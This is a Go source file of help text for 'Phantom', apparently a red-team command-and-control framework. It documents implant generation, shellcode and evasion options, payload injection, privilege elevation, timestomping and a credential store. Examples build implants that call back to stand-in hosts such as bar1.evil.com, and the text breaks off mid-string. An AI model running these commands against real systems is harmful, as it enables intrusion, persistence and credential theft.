package help


import (
	"fmt"
	"image/color"
	"strings"

	"charm.land/lipgloss/v2"
	consts "github.com/cryptdefender3232/phantom/client/constants"
	"github.com/cryptdefender3232/phantom/client/theme"
)

const (
	sep = "."
)

var (

	cmdHelp = map[string]string{
		consts.JobsStr:          jobsHelp,
		consts.SessionsStr:      sessionsHelp,
		consts.BackgroundStr:    backgroundHelp,
		consts.InfoStr:          infoHelp,
		consts.UseStr:           useHelp,
		consts.GenerateStr:      generateHelp,
		consts.StageListenerStr: stageListenerHelp,

		consts.MsfStr:         msfHelp,
		consts.MsfInjectStr:   msfInjectHelp,
		consts.PsStr:          psHelp,
		consts.PingStr:        pingHelp,
		consts.KillStr:        killHelp,
		consts.LsStr:          lsHelp,
		consts.CdStr:          cdHelp,
		consts.PwdStr:         pwdHelp,
		consts.AIStr:          aiHelp,
		consts.AIConfigStr:    aiConfigHelp,
		consts.DocsStr:        docsHelp,
		consts.CatStr:         catHelp,
		consts.EditStr:        editHelp,
		consts.HexEditStr:     hexEditHelp,
		consts.DownloadStr:    downloadHelp,
		consts.GrepStr:        grepHelp,
		consts.HeadStr:        headHelp,
		consts.TailStr:        tailHelp,
		consts.UploadStr:      uploadHelp,
		consts.MkdirStr:       mkdirHelp,
		consts.RmStr:          rmHelp,
		consts.ChtimesStr:     chtimesHelp,
		consts.ProcdumpStr:    procdumpHelp,
		consts.ElevateStr:     elevateHelp,
		consts.RunAsStr:       runAsHelp,
		consts.ImpersonateStr: impersonateHelp,
		consts.RevToSelfStr:   revToSelfHelp,
		consts.ExecuteStr:     executeHelp,
		consts.ExecuteStr + sep + consts.ExecuteChildrenStr: executeChildrenHelp,
		consts.ExecuteAssemblyStr:                           executeAssemblyHelp,
		consts.ExecuteShellcodeStr:                          executeShellcodeHelp,
		consts.MigrateStr:                                   migrateHelp,
		consts.SideloadStr:                                  sideloadHelp,
		consts.TerminateStr:                                 terminateHelp,
		consts.AliasesStr:                                   loadAliasHelp,
		consts.PsExecStr:                                    psExecHelp,
		consts.BackdoorStr:                                  backdoorHelp,
		consts.SpawnDllStr:                                  spawnDllHelp,
		consts.MountStr:                                     mountHelp,
		consts.ShikataGaNai:                                 shikataGaNaiHelp,
		consts.ShellcodeEncodersStr:                         shellcodeEncodersHelp,
		consts.ShellcodeEncodersStr + sep + "encode":        shellcodeEncodersEncodeHelp,

		consts.WebsitesStr:                                  websitesHelp,
		consts.ScreenshotStr:                                screenshotHelp,
		consts.MakeTokenStr:                                 makeTokenHelp,
		consts.EnvStr:                                       getEnvHelp,
		consts.EnvStr + sep + consts.SetStr:                 setEnvHelp,
		consts.RegistryWriteStr:                             regWriteHelp,
		consts.RegistryReadStr:                              regReadHelp,
		consts.RegistryCreateKeyStr:                         regCreateKeyHelp,
		consts.RegistryDeleteKeyStr:                         regDeleteKeyHelp,
		consts.RegistryReadStr + consts.RegistryReadHiveStr: regReadHiveHelp,
		consts.PivotsStr:                                    pivotsHelp,
		consts.WgPortFwdStr:                                 wgPortFwdHelp,
		consts.WgSocksStr:                                   wgSocksHelp,
		consts.SSHStr:                                       sshHelp,
		consts.DLLHijackStr:                                 dllHijackHelp,
		consts.GetPrivsStr:                                  getPrivsHelp,
		consts.ServicesStr:                                  servicesHelp,

		consts.LootStr: lootHelp,

		consts.CredsStr:                       credsHelp,
		consts.CredsStr + sep + consts.AddStr: credsAddHelp,
		consts.CredsStr + sep + consts.AddStr + sep + consts.FileStr: credsAddFileHelp,
		consts.ProfilesStr + sep + consts.NewStr:      newProfileHelp,
		consts.ProfilesStr + sep + consts.GenerateStr: generateProfileHelp,
		consts.ProfilesStr + sep + consts.StageStr:    generateProfileStageHelp,

		consts.ReactionStr:                         reactionHelp,
		consts.ReactionStr + sep + consts.SetStr:   reactionSetHelp,
		consts.ReactionStr + sep + consts.UnsetStr: reactionUnsetHelp,

		consts.Cursed + sep + consts.CursedChrome: cursedChromeHelp,

		consts.BuildersStr: buildersHelp,

		consts.C2ProfileStr: c2ProfilesHelp,
		consts.C2ProfileStr + sep + consts.C2GenerateStr: c2GenerateHelp,
	}

	executeHelp = `[[.Bold]]Command:[[.Normal]] execute <path to executable> [options] -- [args...]

[[.Bold]]About:[[.Normal]] Execute a program on the remote system with optional arguments, note the subprocess 
arguments are be separated from the phantom 'execute' arguments with '--' 
Use [[.Bold]]--background[[.Normal]] to start the process without waiting for output (use [[.Bold]]--stdout[[.Normal]]/[[.Bold]]--stderr[[.Normal]] to redirect).

[[.Bold]]Example:[[.Normal]]
execute /bin/bash --env FOO=1 -- -c env

[*] Execute: /bin/bash [-c env]
[*] Output:
FOO=1
PWD=/Users/moloch/git/phantom
SHLVL=1
_=/usr/bin/env
`

	executeChildrenHelp = `[[.Bold]]Command:[[.Normal]] execute children

[[.Bold]]About:[[.Normal]] List tracked background child processes started with [[.Bold]]execute --background[[.Normal]].
`

	jobsHelp = `[[.Bold]]Command:[[.Normal]] jobs <options>
	[[.Bold]]About:[[.Normal]] Manage jobs/listeners.`

	sessionsHelp = `[[.Bold]]Command:[[.Normal]] sessions <options>
[[.Bold]]About:[[.Normal]] List Phantom sessions, and optionally interact or kill a session. Process integrity information is only available on Windows and is updated each time the getprivs command is executed.`

	backgroundHelp = `[[.Bold]]Command:[[.Normal]] background
[[.Bold]]About:[[.Normal]] Background the active Phantom.`

	infoHelp = `[[.Bold]]Command:[[.Normal]] info <phantom name/session>
[[.Bold]]About:[[.Normal]] Get information about a Phantom by name, or for the active Phantom.`

	aiHelp = `[[.Bold]]Command:[[.Normal]] ai
[[.Bold]]About:[[.Normal]] Launch the Phantom AI Bubble Tea TUI. The AI workspace now loads server-side conversation threads over gRPC, keeps them synced through the shared event stream, and renders conversation transcripts as markdown in the main pane.

[[.Bold]]Example:[[.Normal]]
	use my-session
	ai
`

	aiConfigHelp = `[[.Bold]]Command:[[.Normal]] ai-config
[[.Bold]]About:[[.Normal]] Open a server-side form to update the AI block in server.yaml. The form stores the default provider, model, thinking level, and provider-specific credentials such as the API key and optional base URL.

[[.Bold]]Example:[[.Normal]]
	ai-config
`

	docsHelp = `[[.Bold]]Command:[[.Normal]] docs
[[.Bold]]About:[[.Normal]] Browse the embedded Phantom documentation in a Bubble Tea TUI. The left pane is a searchable docs browser, and the right pane renders markdown with Glow styling.
[[.Bold]]Keys:[[.Normal]] Use / to filter docs, enter to focus the selected document, tab to switch panes, and q to quit.

[[.Bold]]Example:[[.Normal]]
	docs
`

	useHelp = `[[.Bold]]Command:[[.Normal]] use [phantom name/session]
[[.Bold]]About:[[.Normal]] Switch the active Phantom, a valid name must be provided (see sessions).`

	generateHelp = `[[.Bold]]Command:[[.Normal]] generate <options>
[[.Bold]]About:[[.Normal]] Generate a new phantom binary and saves the output to the cwd or a path specified with --save.

[[.Bold]][[.Underline]]++ Command and Control ++[[.Normal]]
You must specificy at least one c2 endpoint when generating an implant, this can be one or more of --mtls, --wg, --http, or --dns, --named-pipe, or --tcp-pivot.
The command requires at least one use of --mtls, --wg, --http, or --dns, --named-pipe, or --tcp-pivot.

The follow command is used to generate a phantom Windows executable (PE) file, that will connect back to the server using mutual-TLS:
	generate --mtls foo.example.com 

The follow command is used to generate a phantom Windows executable (PE) file, that will connect back to the server using Wireguard on UDP port 9090,
then connect to TCP port 1337 on the server's virtual tunnel interface to retrieve new wireguard keys, re-establish the wireguard connection using the new keys, 
then connect to TCP port 8888 on the server's virtual tunnel interface to establish c2 comms.
	generate --wg 3.3.3.3:9090 --key-exchange 1337 --tcp-comms 8888

You can also stack the C2 configuration with multiple protocols:
	generate --os linux --mtls example.com,domain.com --http bar1.evil.com,bar2.attacker.com --dns baz.cryptdefender3232.github.io


[[.Bold]][[.Underline]]++ Formats ++[[.Normal]]
Supported output formats include Windows PE, Windows DLL, Windows shellcode, macOS Mach-O, macOS shellcode (arm64),
Linux ELF, and Linux shellcode (amd64/arm64). The output format is controlled with the --os and --format flags.

To output a 64bit Windows PE file (defaults to WinPE/64bit), either of the following command would be used:
	generate --mtls foo.example.com 
	generate --os windows --arch 64bit --mtls foo.example.com

A Windows DLL can be generated with the following command:
	generate --format shared --mtls foo.example.com

To output a MacOS Mach-O executable file, the following command would be used
	generate --os mac --mtls foo.example.com 

To output a Linux ELF executable file, the following command would be used:
	generate --os linux --mtls foo.example.com 


[[.Bold]][[.Underline]]++ Shellcode Options ++[[.Normal]]
When generating shellcode (--format shellcode), you can tune the shellcode generator:
	--shellcode-encoder <name|none> # Apply a shellcode encoder (see: shellcode-encoders)
	--shellcode-compress        # Enable aPLib compression (windows, macOS, and Linux)
	--shellcode-entropy 1|2|3   # (windows only) Entropy: 1=none (default), 2=random names, 3=random+encrypt
	--shellcode-exitopt 1|2|3   # (windows only) Exit behavior: 1=exit thread (default), 2=exit process, 3=block
	--shellcode-bypass 1|2|3    # (windows only) Bypass: 1=none, 2=abort on failure, 3=continue (default)
	--shellcode-headers 1|2     # (windows only) PE headers: 1=overwrite (default), 2=keep
	--shellcode-thread          # (windows only) Unmanaged EXE: run entrypoint as a new thread
	--shellcode-unicode         # (windows only) Unmanaged DLL: pass Unicode command line
	--shellcode-oep <uint32>    # (windows only) Override original entry point (0=default)

Note: macOS and Linux shellcode currently only support --shellcode-compress; other options are Windows-only.


[[.Bold]][[.Underline]]++ DNS Canaries ++[[.Normal]]
DNS canaries are unique per-binary domains that are deliberately NOT obfuscated during the compilation process. 
This is done so that these unique domains show up if someone runs 'strings' on the binary, if they then attempt 
to probe the endpoint or otherwise resolve the domain you'll be alerted that your implant has been discovered, 
and which implant file was discovered along with any affected sessions.

[[.Bold]]Important:[[.Normal]] You must have a DNS listener/server running to detect the DNS queries (see the "dns" command).

Unique canary subdomains are automatically generated and inserted using the --canary flag. You can view previously generated 
canaries and their status using the "canaries" command:
	generate --mtls foo.example.com --canary 1.foobar.com

[[.Bold]][[.Underline]]++ Execution Limits ++[[.Normal]]
Execution limits can be used to restrict the execution of a Phantom implant to machines with specific configurations.

[[.Bold]][[.Underline]]++ Profiles ++[[.Normal]]
Due to the large number of options and C2s this can be a lot of typing. If you'd like to have a reusable a Phantom config
see 'help profiles new'. All "generate" flags can be saved into a profile, you can view existing profiles with the "profiles"
command.
`
	stageListenerHelp = `[[.Bold]]Command:[[.Normal]] stage-listener <options>
[[.Bold]]About:[[.Normal]] Starts a stager listener bound to a Phantom profile.
[[.Bold]]Examples:[[.Normal]] 

The following command will start a TCP listener on 1.2.3.4:8080, and link the [[.Bold]]my-phantom-profile[[.Normal]] profile to it.
When a stager calls back to this URL, a phantom corresponding to the said profile will be sent.

stage-listener --url tcp:

To create a profile, use the [[.Bold]]profiles new[[.Normal]] command. A common scenario is to create a profile that generates a shellcode, which can act as a stage 2:

profiles new --format shellcode --mtls 1.2.3.4 --skip-symbols windows-shellcode
`

	newProfileHelp = `[[.Bold]]Command:[[.Normal]] new <options> <profile name>
[[.Bold]]About:[[.Normal]] Create a new profile with a given name and options, a name is required.

[[.Bold]][[.Underline]]++ Profiles ++[[.Normal]]
Profiles are an easy way to save an implant configuration and easily generate multiple copies of the binary with the same
settings. Generated implants will still have per-binary certificates/obfuscation/etc. This command is used with "profiles generate":
	profiles new --mtls foo.example.com --canary 1.foobar.com my-profile-name
	profiles generate my-profile-name
`

	generateProfileHelp = `[[.Bold]]Command:[[.Normal]] generate [name] <options>
[[.Bold]]About:[[.Normal]] Generate an implant from a saved profile (see 'profiles new --help').`

	generateProfileStageHelp = `[[.Bold]]Command:[[.Normal]] stage [name] <options>
	[[.Bold]]About:[[.Normal]] Generate and encrypt or encode an implant from a saved profile (see 'profiles stage --help').`

	msfHelp = `[[.Bold]]Command:[[.Normal]] msf [--lhost] <options>
[[.Bold]]About:[[.Normal]] Execute a metasploit payload in the current process.`

	msfInjectHelp = `[[.Bold]]Command:[[.Normal]] inject [--pid] [--lhost] <options>
[[.Bold]]About:[[.Normal]] Execute a metasploit payload in a remote process.`

	psHelp = `[[.Bold]]Command:[[.Normal]] ps <options>
[[.Bold]]About:[[.Normal]] List processes on remote system.`

	pingHelp = `[[.Bold]]Command:[[.Normal]] ping <implant name/session>
[[.Bold]]About:[[.Normal]] Ping session by name or the active session. This does NOT send an ICMP packet, it just sends a small 
C2 message round trip to ensure the remote implant is still responding to commands.`

	killHelp = `[[.Bold]]Command:[[.Normal]] kill <implant name/session>
[[.Bold]]About:[[.Normal]] Kill a remote implant process (does not delete file).`

	lsHelp = `[[.Bold]]Command:[[.Normal]] ls <remote path>
[[.Bold]]About:[[.Normal]] List remote files in current directory, or path if provided.

[[.Bold]][[.Underline]]Sorting[[.Normal]]
Directory and file listings are sorted by name in ascending order by default.  Listings can also be sorted by size (-s) and modified time (-m).  All sorts can be reversed with -r.

[[.Bold]][[.Underline]]Filters[[.Normal]]
Filters are a way to limit search results to directory and file names matching given criteria.

Filters are specified after the path.  A blank path will filter on names in the current directory.  For example:
/etc/passwd will display the listing for /etc/passwd.  "/etc/" is the path, and "passwd" is the filter.

Directory and file listings can be filtered using the following patterns:
'*': Wildcard, matches any sequence of non-path separators (slashes)
	Example: n*.txt will match all file and directory names starting with n and ending with .txt

'?': Single character wildcard, matches a single non-path separator (slashes)
	Example: s?iver will match all file and directory names starting with s followed by any non-separator character and ending with iver.

'[{range}]': Match a range of characters.  Ranges are specified with '-'. This is usually combined with other patterns. Ranges can be negated with '^'.
	Example: [a-c] will match the characters a, b, and c.  [a-c]* will match all directory and file names that start with a, b, or c.
		^[r-u] will match all characters except r, s, t, and u.

If you need to match a special character (*, ?, '-', '[', ']', '\\'), place '\\' in front of it (example: \\?).
On Windows, escaping is disabled. Instead, '\\' is treated as path separator.
`

	cdHelp = `[[.Bold]]Command:[[.Normal]] cd [remote path]
[[.Bold]]About:[[.Normal]] Change working directory of the active session.`

	pwdHelp = `[[.Bold]]Command:[[.Normal]] pwd
[[.Bold]]About:[[.Normal]] Print working directory of the active session.`

	mkdirHelp = `[[.Bold]]Command:[[.Normal]] mkdir [remote path]
[[.Bold]]About:[[.Normal]] Create a remote directory.`

	rmHelp = `[[.Bold]]Command:[[.Normal]] rm [remote path]
[[.Bold]]About:[[.Normal]] Delete a remote file or directory.`

	chtimesHelp = `[[.Bold]]Command:[[.Normal]] chtimes [--unix | --unix-ms | --rfc3339 | --rfc1123] <path> <atime> <mtime>
[[.Bold]]About:[[.Normal]] Change access and modification times on a file (timestomp).

[[.Bold]][[.Underline]]Time Formats[[.Normal]]
Default (datetime): "2006-01-02 15:04:05"
--unix: 1704067200
--unix-ms: 1704067200000
--rfc3339: 2024-01-01T00:00:00Z
--rfc1123: Mon, 02 Jan 2006 15:04:05 MST

[[.Bold]][[.Underline]]Examples[[.Normal]]
chtimes /tmp/file "2024-01-01 12:34:56" "2024-01-01 12:35:56"
chtimes --unix /tmp/file 1704112496 1704112556
chtimes --unix-ms /tmp/file 1704112496000 1704112556000
chtimes --rfc3339 /tmp/file 2024-01-01T12:34:56Z 2024-01-01T12:35:56Z
chtimes --rfc1123 /tmp/file "Mon, 02 Jan 2006 15:04:05 MST" "Mon, 02 Jan 2006 16:04:05 MST"
`

	catHelp = `[[.Bold]]Command:[[.Normal]] cat <remote path> 
[[.Bold]]About:[[.Normal]] Cat a remote file to stdout.`

	editHelp = `[[.Bold]]Command:[[.Normal]] edit <remote path>
[[.Bold]]About:[[.Normal]] Download a remote text file, edit it in a built-in TUI editor, and optionally upload changes.
[[.Bold]]Keys:[[.Normal]] Normal mode uses vim-like navigation (h/j/k/l) and insert mode (i). Use :wq to save+quit or :q to quit.
[[.Bold]]Syntax:[[.Normal]] Use --syntax <lexer> to force a lexer or --syntax-select to pick one interactively.
[[.Bold]]Line Numbers:[[.Normal]] Use --line-numbers to start with line numbers on; toggle with :n.`

	hexEditHelp = `[[.Bold]]Command:[[.Normal]] hex-edit [--max-size <size>] [--offset <byte offset>] <remote path>
[[.Bold]]About:[[.Normal]] Download a remote file and edit it in a built-in hex editor, then optionally upload changes.
[[.Bold]]Keys:[[.Normal]] Normal mode uses vim-like navigation (h/j/k/l). Use i for hex edit mode, a for ASCII edit mode, :wq to save+quit or :q to quit.
[[.Bold]]Size Limit:[[.Normal]] Default max size is 8MB. Use --max-size to override (e.g., 512KB, 12MB).
[[.Bold]]Offset:[[.Normal]] Use --offset to jump to a specific byte offset when opening the file.`

	downloadHelp = `[[.Bold]]Command:[[.Normal]] download [remote src] <local dst>
[[.Bold]]About:[[.Normal]] Download a file or directory from the remote system. Directories will be downloaded as a gzipped TAR file.
[[.Bold]][[.Underline]]Filters[[.Normal]]
Filters are a way to limit downloads to file names matching given criteria. Filters DO NOT apply to directory names.

Filters are specified after the path.  A blank path will filter on names in the current directory.  For example:
download /etc

More information: https:
`

	buildersHelp = `[[.Bold]]Command:[[.Normal]] builders
[[.Bold]]About:[[.Normal]] Lists external builders currently registered with the server.

External builders allow the Phantom server offload implant builds onto external machines.
For more information: https:
`

	credsHelp = `[[.Bold]]Command:[[.Normal]] creds
[[.Bold]]About:[[.Normal]] Manage credentials database.
`

	credsAddHelp = `[[.Bold]]Command:[[.Normal]] creds add
[[.Bold]]About:[[.Normal]] Add a credential to the database

[[.Bold]]Hash Types:[[.Normal]]
Phantom uses the same hash identifiers as Hashcat (use the #):

    # | Name                                                       | Category
======+============================================================+======================================
  900 | MD4                                                        | Raw Hash
    0 | MD5                                                        | Raw Hash
  100 | SHA1                                                       | Raw Hash
 1300 | SHA2-224                                                   | Raw Hash
 1400 | SHA2-256                                                   | Raw Hash
10800 | SHA2-384                                                   | Raw Hash
 1700 | SHA2-512                                                   | Raw Hash
17300 | SHA3-224                                                   | Raw Hash
17400 | SHA3-256                                                   | Raw Hash
17500 | SHA3-384                                                   | Raw Hash
17600 | SHA3-512                                                   | Raw Hash
 6000 | RIPEMD-160                                                 | Raw Hash
  600 | BLAKE2b-512                                                | Raw Hash
11700 | GOST R 34.11-2012 (Streebog) 256-bit, big-endian           | Raw Hash
11800 | GOST R 34.11-2012 (Streebog) 512-bit, big-endian           | Raw Hash
 6900 | GOST R 34.11-94                                            | Raw Hash
17010 | GPG (AES-128/AES-256 (SHA-1($pass)))                       | Raw Hash
 5100 | Half MD5                                                   | Raw Hash
17700 | Keccak-224                                                 | Raw Hash
17800 | Keccak-256                                                 | Raw Hash
17900 | Keccak-384                                                 | Raw Hash
18000 | Keccak-512                                                 | Raw Hash
 6100 | Whirlpool                                                  | Raw Hash
10100 | SipHash                                                    | Raw Hash
   70 | md5(utf16le($pass))                                        | Raw Hash
  170 | sha1(utf16le($pass))                                       | Raw Hash
 1470 | sha256(utf16le($pass))                                     | Raw Hash
10870 | sha384(utf16le($pass))                                     | Raw Hash
 1770 | sha512(utf16le($pass))                                     | Raw Hash
  610 | BLAKE2b-512($pass.$salt)                                   | Raw Hash salted and/or iterated
  620 | BLAKE2b-512($salt.$pass)                                   | Raw Hash salted and/or iterated
   10 | md5($pass.$salt)                                           | Raw Hash salted and/or iterated
   20 | md5($salt.$pass)                                           | Raw Hash salted and/or iterated
 3800 | md5($salt.$pass.$salt)                                     | Raw Hash salted and/or iterated
 3710 | md5($salt.md5($pass))                                      | Raw Hash salted and/or iterated
 4110 | md5($salt.md5($pass.$salt))                                | Raw Hash salted and/or iterated
 4010 | md5($salt.md5($salt.$pass))                                | Raw Hash salted and/or iterated
21300 | md5($salt.sha1($salt.$pass))                               | Raw Hash salted and/or iterated
   40 | md5($salt.utf16le($pass))                                  | Raw Hash salted and/or iterated
 2600 | md5(md5($pass))                                            | Raw Hash salted and/or iterated
 3910 | md5(md5($pass).md5($salt))                                 | Raw Hash salted and/or iterated
 3500 | md5(md5(md5($pass)))                                       | Raw Hash salted and/or iterated
 4400 | md5(sha1($pass))                                           | Raw Hash salted and/or iterated
 4410 | md5(sha1($pass).$salt)                                     | Raw Hash salted and/or iterated
20900 | md5(sha1($pass).md5($pass).sha1($pass))                    | Raw Hash salted and/or iterated
21200 | md5(sha1($salt).md5($pass))                                | Raw Hash salted and/or iterated
 4300 | md5(strtoupper(md5($pass)))                                | Raw Hash salted and/or iterated
   30 | md5(utf16le($pass).$salt)                                  | Raw Hash salted and/or iterated
  110 | sha1($pass.$salt)                                          | Raw Hash salted and/or iterated
  120 | sha1($salt.$pass)                                          | Raw Hash salted and/or iterated
 4900 | sha1($salt.$pass.$salt)                                    | Raw Hash salted and/or iterated
 4520 | sha1($salt.sha1($pass))                                    | Raw Hash salted and/or iterated
24300 | sha1($salt.sha1($pass.$salt))                              | Raw Hash salted and/or iterated
  140 | sha1($salt.utf16le($pass))                                 | Raw Hash salted and/or iterated
19300 | sha1($salt1.$pass.$salt2)                                  | Raw Hash salted and/or iterated
14400 | sha1(CX)                                                   | Raw Hash salted and/or iterated
 4700 | sha1(md5($pass))                                           | Raw Hash salted and/or iterated
 4710 | sha1(md5($pass).$salt)                                     | Raw Hash salted and/or iterated
21100 | sha1(md5($pass.$salt))                                     | Raw Hash salted and/or iterated
18500 | sha1(md5(md5($pass)))                                      | Raw Hash salted and/or iterated
 4500 | sha1(sha1($pass))                                          | Raw Hash salted and/or iterated
 4510 | sha1(sha1($pass).$salt)                                    | Raw Hash salted and/or iterated
 5000 | sha1(sha1($salt.$pass.$salt))                              | Raw Hash salted and/or iterated
  130 | sha1(utf16le($pass).$salt)                                 | Raw Hash salted and/or iterated
 1410 | sha256($pass.$salt)                                        | Raw Hash salted and/or iterated
 1420 | sha256($salt.$pass)                                        | Raw Hash salted and/or iterated
22300 | sha256($salt.$pass.$salt)                                  | Raw Hash salted and/or iterated
20720 | sha256($salt.sha256($pass))                                | Raw Hash salted and/or iterated
21420 | sha256($salt.sha256_bin($pass))                            | Raw Hash salted and/or iterated
 1440 | sha256($salt.utf16le($pass))                               | Raw Hash salted and/or iterated
20800 | sha256(md5($pass))                                         | Raw Hash salted and/or iterated
20710 | sha256(sha256($pass).$salt)                                | Raw Hash salted and/or iterated
21400 | sha256(sha256_bin($pass))                                  | Raw Hash salted and/or iterated
 1430 | sha256(utf16le($pass).$salt)                               | Raw Hash salted and/or iterated
10810 | sha384($pass.$salt)                                        | Raw Hash salted and/or iterated
10820 | sha384($salt.$pass)                                        | Raw Hash salted and/or iterated
10840 | sha384($salt.utf16le($pass))                               | Raw Hash salted and/or iterated
10830 | sha384(utf16le($pass).$salt)                               | Raw Hash salted and/or iterated
 1710 | sha512($pass.$salt)                                        | Raw Hash salted and/or iterated
 1720 | sha512($salt.$pass)                                        | Raw Hash salted and/or iterated
 1740 | sha512($salt.utf16le($pass))                               | Raw Hash salted and/or iterated
 1730 | sha512(utf16le($pass).$salt)                               | Raw Hash salted and/or iterated
   50 | HMAC-MD5 (key = $pass)                                     | Raw Hash authenticated
   60 | HMAC-MD5 (key = $salt)                                     | Raw Hash authenticated
  150 | HMAC-SHA1 (key = $pass)                                    | Raw Hash authenticated
  160 | HMAC-SHA1 (key = $salt)                                    | Raw Hash authenticated
 1450 | HMAC-SHA256 (key = $pass)                                  | Raw Hash authenticated
 1460 | HMAC-SHA256 (key = $salt)                                  | Raw Hash authenticated
 1750 | HMAC-SHA512 (key = $pass)                                  | Raw Hash authenticated
 1760 | HMAC-SHA512 (key = $salt)                                  | Raw Hash authenticated
11750 | HMAC-Streebog-256 (key = $pass), big-endian                | Raw Hash authenticated
11760 | HMAC-Streebog-256 (key = $salt), big-endian                | Raw Hash authenticated
11850 | HMAC-Streebog-512 (key = $pass), big-endian                | Raw Hash authenticated
11860 | HMAC-Streebog-512 (key = $salt), big-endian                | Raw Hash authenticated
28700 | Amazon AWS4-HMAC-SHA256                                    | Raw Hash authenticated
11500 | CRC32                                                      | Raw Checksum
27900 | CRC32C                                                     | Raw Checksum
28000 | CRC64Jones                                                 | Raw Checksum
18700 | Java Object hashCode()                                     | Raw Checksum
25700 | MurmurHash                                                 | Raw Checksum
27800 | MurmurHash3                                                | Raw Checksum
14100 | 3DES (PT = $salt, key = $pass)                             | Raw Cipher, Known-plaintext attack
14000 | DES (PT = $salt, key = $pass)                              | Raw Cipher, Known-plaintext attack
26401 | AES-128-ECB NOKDF (PT = $salt, key = $pass)                | Raw Cipher, Known-plaintext attack
26402 | AES-192-ECB NOKDF (PT = $salt, key = $pass)                | Raw Cipher, Known-plaintext attack
26403 | AES-256-ECB NOKDF (PT = $salt, key = $pass)                | Raw Cipher, Known-plaintext attack
15400 | ChaCha20                                                   | Raw Cipher, Known-plaintext attack
14500 | Linux Kernel Crypto API (2.4)                              | Raw Cipher, Known-plaintext attack
14900 | Skip32 (PT = $salt, key = $pass)                           | Raw Cipher, Known-plaintext attack
11900 | PBKDF2-HMAC-MD5                                            | Generic KDF
12000 | PBKDF2-HMAC-SHA1                                           | Generic KDF
10900 | PBKDF2-HMAC-SHA256                                         | Generic KDF
12100 | PBKDF2-HMAC-SHA512                                         | Generic KDF
 8900 | scrypt                                                     | Generic KDF
  400 | phpass                                                     | Generic KDF
16100 | TACACS+                                                    | Network Protocol
11400 | SIP digest authentication (MD5)                            | Network Protocol
 5300 | IKE-PSK MD5                                                | Network Protocol
 5400 | IKE-PSK SHA1                                               | Network Protocol
25100 | SNMPv3 HMAC-MD5-96                                         | Network Protocol
25000 | SNMPv3 HMAC-MD5-96/HMAC-SHA1-96                            | Network Protocol
25200 | SNMPv3 HMAC-SHA1-96                                        | Network Protocol
26700 | SNMPv3 HMAC-SHA224-128                                     | Network Protocol
26800 | SNMPv3 HMAC-SHA256-192                                     | Network Protocol
26900 | SNMPv3 HMAC-SHA384-256                                     | Network Protocol
27300 | SNMPv3 HMAC-SHA512-384                                     | Network Protocol
 2500 | WPA-EAPOL-PBKDF2                                           | Network Protocol
 2501 | WPA-EAPOL-PMK                                              | Network Protocol
22000 | WPA-PBKDF2-PMKID+EAPOL                                     | Network Protocol
22001 | WPA-PMK-PMKID+EAPOL                                        | Network Protocol
16800 | WPA-PMKID-PBKDF2                                           | Network Protocol
16801 | WPA-PMKID-PMK                                              | Network Protocol
 7300 | IPMI2 RAKP HMAC-SHA1                                       | Network Protocol
10200 | CRAM-MD5                                                   | Network Protocol
16500 | JWT (JSON Web Token)                                       | Network Protocol
29200 | Radmin3                                                    | Network Protocol
19600 | Kerberos 5, etype 17, TGS-REP                              | Network Protocol
19800 | Kerberos 5, etype 17, Pre-Auth                             | Network Protocol
28800 | Kerberos 5, etype 17, DB                                   | Network Protocol
19700 | Kerberos 5, etype 18, TGS-REP                              | Network Protocol
19900 | Kerberos 5, etype 18, Pre-Auth                             | Network Protocol
28900 | Kerberos 5, etype 18, DB                                   | Network Protocol
 7500 | Kerberos 5, etype 23, AS-REQ Pre-Auth                      | Network Protocol
13100 | Kerberos 5, etype 23, TGS-REP                              | Network Protocol
18200 | Kerberos 5, etype 23, AS-REP                               | Network Protocol
 5500 | NetNTLMv1 / NetNTLMv1+ESS                                  | Network Protocol
27000 | NetNTLMv1 / NetNTLMv1+ESS (NT)                             | Network Protocol
 5600 | NetNTLMv2                                                  | Network Protocol
27100 | NetNTLMv2 (NT)                                             | Network Protocol
29100 | Flask Session Cookie ($salt.$salt.$pass)                   | Network Protocol
 4800 | iSCSI CHAP authentication, MD5(CHAP)                       | Network Protocol
 8500 | RACF                                                       | Operating System
 6300 | AIX {smd5}                                                 | Operating System
 6700 | AIX {ssha1}                                                | Operating System
 6400 | AIX {ssha256}                                              | Operating System
 6500 | AIX {ssha512}                                              | Operating System
 3000 | LM                                                         | Operating System
19000 | QNX /etc/shadow (MD5)                                      | Operating System
19100 | QNX /etc/shadow (SHA256)                                   | Operating System
19200 | QNX /etc/shadow (SHA512)                                   | Operating System
15300 | DPAPI masterkey file v1 (context 1 and 2)                  | Operating System
15310 | DPAPI masterkey file v1 (context 3)                        | Operating System
15900 | DPAPI masterkey file v2 (context 1 and 2)                  | Operating System
15910 | DPAPI masterkey file v2 (context 3)                        | Operating System
 7200 | GRUB 2                                                     | Operating System
12800 | MS-AzureSync PBKDF2-HMAC-SHA256                            | Operating System
12400 | BSDi Crypt, Extended DES                                   | Operating System
 1000 | NTLM                                                       | Operating System
 9900 | Radmin2                                                    | Operating System
 5800 | Samsung Android Password/PIN                               | Operating System
28100 | Windows Hello PIN/Password                                 | Operating System
13800 | Windows Phone 8+ PIN/password                              | Operating System
 2410 | Cisco-ASA MD5                                              | Operating System
 9200 | Cisco-IOS $8$ (PBKDF2-SHA256)                              | Operating System
 9300 | Cisco-IOS $9$ (scrypt)                                     | Operating System
 5700 | Cisco-IOS type 4 (SHA256)                                  | Operating System
 2400 | Cisco-PIX MD5                                              | Operating System
 8100 | Citrix NetScaler (SHA1)                                    | Operating System
22200 | Citrix NetScaler (SHA512)                                  | Operating System
 1100 | Domain Cached Credentials (DCC), MS Cache                  | Operating System
 2100 | Domain Cached Credentials 2 (DCC2), MS Cache 2             | Operating System
 7000 | FortiGate (FortiOS)                                        | Operating System
26300 | FortiGate256 (FortiOS256)                                  | Operating System
  125 | ArubaOS                                                    | Operating System
  501 | Juniper IVE                                                | Operating System
   22 | Juniper NetScreen/SSG (ScreenOS)                           | Operating System
15100 | Juniper/NetBSD sha1crypt                                   | Operating System
26500 | iPhone passcode (UID key + System Keybag)                  | Operating System
  122 | macOS v10.4, macOS v10.5, macOS v10.6                      | Operating System
 1722 | macOS v10.7                                                | Operating System
 7100 | macOS v10.8+ (PBKDF2-SHA512)                               | Operating System
 3200 | bcrypt $2*$, Blowfish (Unix)                               | Operating System
  500 | md5crypt, MD5 (Unix), Cisco-IOS $1$ (MD5)                  | Operating System
 1500 | descrypt, DES (Unix), Traditional DES                      | Operating System
29000 | sha1($salt.sha1(utf16le($username).':'.utf16le($pass)))    | Operating System
 7400 | sha256crypt $5$, SHA256 (Unix)                             | Operating System
 1800 | sha512crypt $6$, SHA512 (Unix)                             | Operating System
